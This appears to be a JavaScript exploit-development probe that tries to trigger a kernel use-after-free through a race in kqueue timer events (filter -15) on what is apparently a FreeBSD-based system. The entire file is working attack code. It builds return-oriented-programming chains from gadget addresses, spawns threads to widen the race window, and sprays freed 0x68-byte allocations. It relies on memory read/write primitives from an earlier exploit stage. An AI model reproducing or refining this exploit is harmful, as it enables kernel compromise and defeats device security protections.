// probe144 — EVFILT -15 UAF attempt with a compressed expiry burst.
//
// probe143 run 2 proved the compressed burst builds a task backlog: with
// ts_i = 3000 us - 2.39 us*i the 768 expiries collapsed into a ~750 us window
// and a sentinel armed inside that window completed ~0.9 ms after its own
// deadline (it sat behind the queued decoy tasks).
//
// This probe turns the burst into the attempt:
//
//   1. decoys: ts_i = 3000 - 2.39*i us  (deadlines ~tvB+1.16..1.91 ms)
//   2. victims: ts = +2.0 ms, armed right after the decoys, deadline just
//      after the burst's end -> prompt callout, task queued behind the
//      remaining decoy tasks (~0.9 ms of cover).
//   3. spawn 8 blocking-GET ticklers (after the burst is fully armed).
//   4. sleep 1.8 ms -> wake ~0.1 ms after the victim callouts.
//   5. sweep {EV_DELETE victim j; EV_ADD 99 s fresh -15} pairs with short
//      sleds; the fresh malloc(0x68) reuses the just-freed hook.
//   6. 100 ms sleep, non-blocking GET oracle on the victims' kqueue.
const P144_NDEC = 768;
const P144_NVIC = 6;
const P144_NTICK = 8;
const P144_C_US = 3000;
const P144_SLOPE_NS = 2390;
const P144_VIC_US = 2000;
const P144_SLEEP1_US = 1800;
const P144_SLEEP2_US = 100000;
const P144_SLEDS = [10, 20, 30, 40, 30, 20];
const P144_DEC_ID0 = 0x1000;
const P144_VIC_ID0 = 0x3000;
const P144_RCL_ID0 = 0x4000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const GETPID = S(0x1ba50);
  const GETTIMEOFDAY = S(0x1d930);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const US = 1n << 64n;
  const frac_ns = (ns) => (BigInt(ns) * US) / 1000000000n;

  const tsVic = m(16);
  write64(tsVic + 0, 0);
  write64(tsVic + 8, frac_ns(P144_VIC_US * 1000));
  const tsLong = m(16);
  write64(tsLong + 0, 99);
  write64(tsLong + 8, 0);
  const tsZero = m(16);
  write64(tsZero + 0, 0);
  write64(tsZero + 8, 0);
  const tsSleep1 = m(16);
  write64(tsSleep1 + 0, 0);
  write64(tsSleep1 + 8, BigInt(P144_SLEEP1_US) * 1000n);
  const tsSleep2 = m(16);
  write64(tsSleep2 + 0, 0);
  write64(tsSleep2 + 8, BigInt(P144_SLEEP2_US) * 1000n);

  const chAt = (cbase, i, ident, filter, flags, fflags, data, udata) => {
    const p = cbase + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };

  const decCh = m(P144_NDEC * 0x20);
  for (let i = 0; i < P144_NDEC; i++) {
    const ts = m(16);
    const ns = P144_C_US * 1000 - P144_SLOPE_NS * i;
    write64(ts + 0, 0);
    write64(ts + 8, frac_ns(ns));
    chAt(decCh, i, P144_DEC_ID0 + i, -15, 0x1 | 0x10, 0, ts, 0);
  }

  const vicCh = m(P144_NVIC * 0x20);
  for (let i = 0; i < P144_NVIC; i++)
    chAt(vicCh, i, P144_VIC_ID0 + i, -15, 0x1 | 0x10, 0, tsVic, 0);

  const sweepCh = m(P144_NVIC * 2 * 0x20);
  for (let j = 0; j < P144_NVIC; j++) {
    chAt(sweepCh, j * 2 + 0, P144_VIC_ID0 + j, -15, 0x2, 0, 0, 0);
    chAt(sweepCh, j * 2 + 1, P144_RCL_ID0 + j, -15, 0x1 | 0x10, 0, tsLong, 0);
  }

  const evbuf = m(8 * 0x20);
  const tvA = m(16);
  const tvB = m(16);
  const tvC = m(16);
  const tvD = m(16);
  const tvE = m(16);

  const threads = [];
  for (let k = 0; k < P144_NTICK; k++) {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x400;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0);
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0);
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x400);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    threads.push({ st, H, param });
  }
  const patchKdSlots = (addr) => {
    for (const th of threads) write64(th.H + 16 + 8, addr);
  };

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kdSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kqd' });
  const kSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });

  calls.push({ raw: [t.pop_rdi, tvA, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvA' });
  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd' });
  calls.push({ raw: [t.pop_r8, 0, t.pop_r9, 0], tag: 'zero89' });

  const decSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, decCh, t.pop_rdx, P144_NDEC, t.pop_rcx, 0, KEVENT, t.pop_rdi, decSlot, t.store_rax],
    tag: 'dec',
  });
  calls.push({ raw: [t.pop_rdi, tvB, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvB' });

  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK' });
  const vicSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, vicCh, t.pop_rdx, P144_NVIC, t.pop_rcx, 0, KEVENT, t.pop_rdi, vicSlot, t.store_rax],
    tag: 'vic',
  });
  calls.push({ raw: [t.pop_rdi, tvC, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvC' });

  for (let k = 0; k < P144_NTICK; k++)
    calls.push({ address: THR_NEW, args: [threads[k].param, 0x68], tag: 'thr' + k });
  calls.push({ raw: [t.pop_rdi, tvD, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvD' });

  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep1, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep1',
  });
  calls.push({ raw: [t.pop_rdi, tvE, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvE' });

  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK2' });
  for (let j = 0; j < P144_NVIC; j++) {
    const sled = [];
    for (let i = 0; i < P144_SLEDS[j]; i++) sled.push(GETPID);
    if (sled.length) calls.push({ raw: sled, tag: 'sled' + j });
    const chg = sweepCh + j * 2 * 0x20;
    const swSlot = nextSlot();
    calls.push({
      raw: [
        t.pop_rdi, kSlot, MOV_EDI,
        t.pop_rsi, chg,
        t.pop_rdx, 2,
        t.pop_rcx, 0,
        KEVENT,
        t.pop_rdi, swSlot, t.store_rax,
      ],
      tag: 'sw' + j,
    });
  }

  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep2, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep2',
  });

  const getSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kSlot, MOV_EDI,
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, evbuf,
      t.pop_r8, 8,
      t.pop_r9, tsZero,
      KEVENT,
      t.pop_rdi, getSlot, t.store_rax,
    ],
    tag: 'get',
  });

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  patchKdSlots(kdSlot);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'ev', addr: evbuf, length: 64 },
    { tag: 'tvA', addr: tvA, length: 16 },
    { tag: 'tvB', addr: tvB, length: 16 },
    { tag: 'tvC', addr: tvC, length: 16 },
    { tag: 'tvD', addr: tvD, length: 16 },
    { tag: 'tvE', addr: tvE, length: 16 },
  ];
  return calls;
}
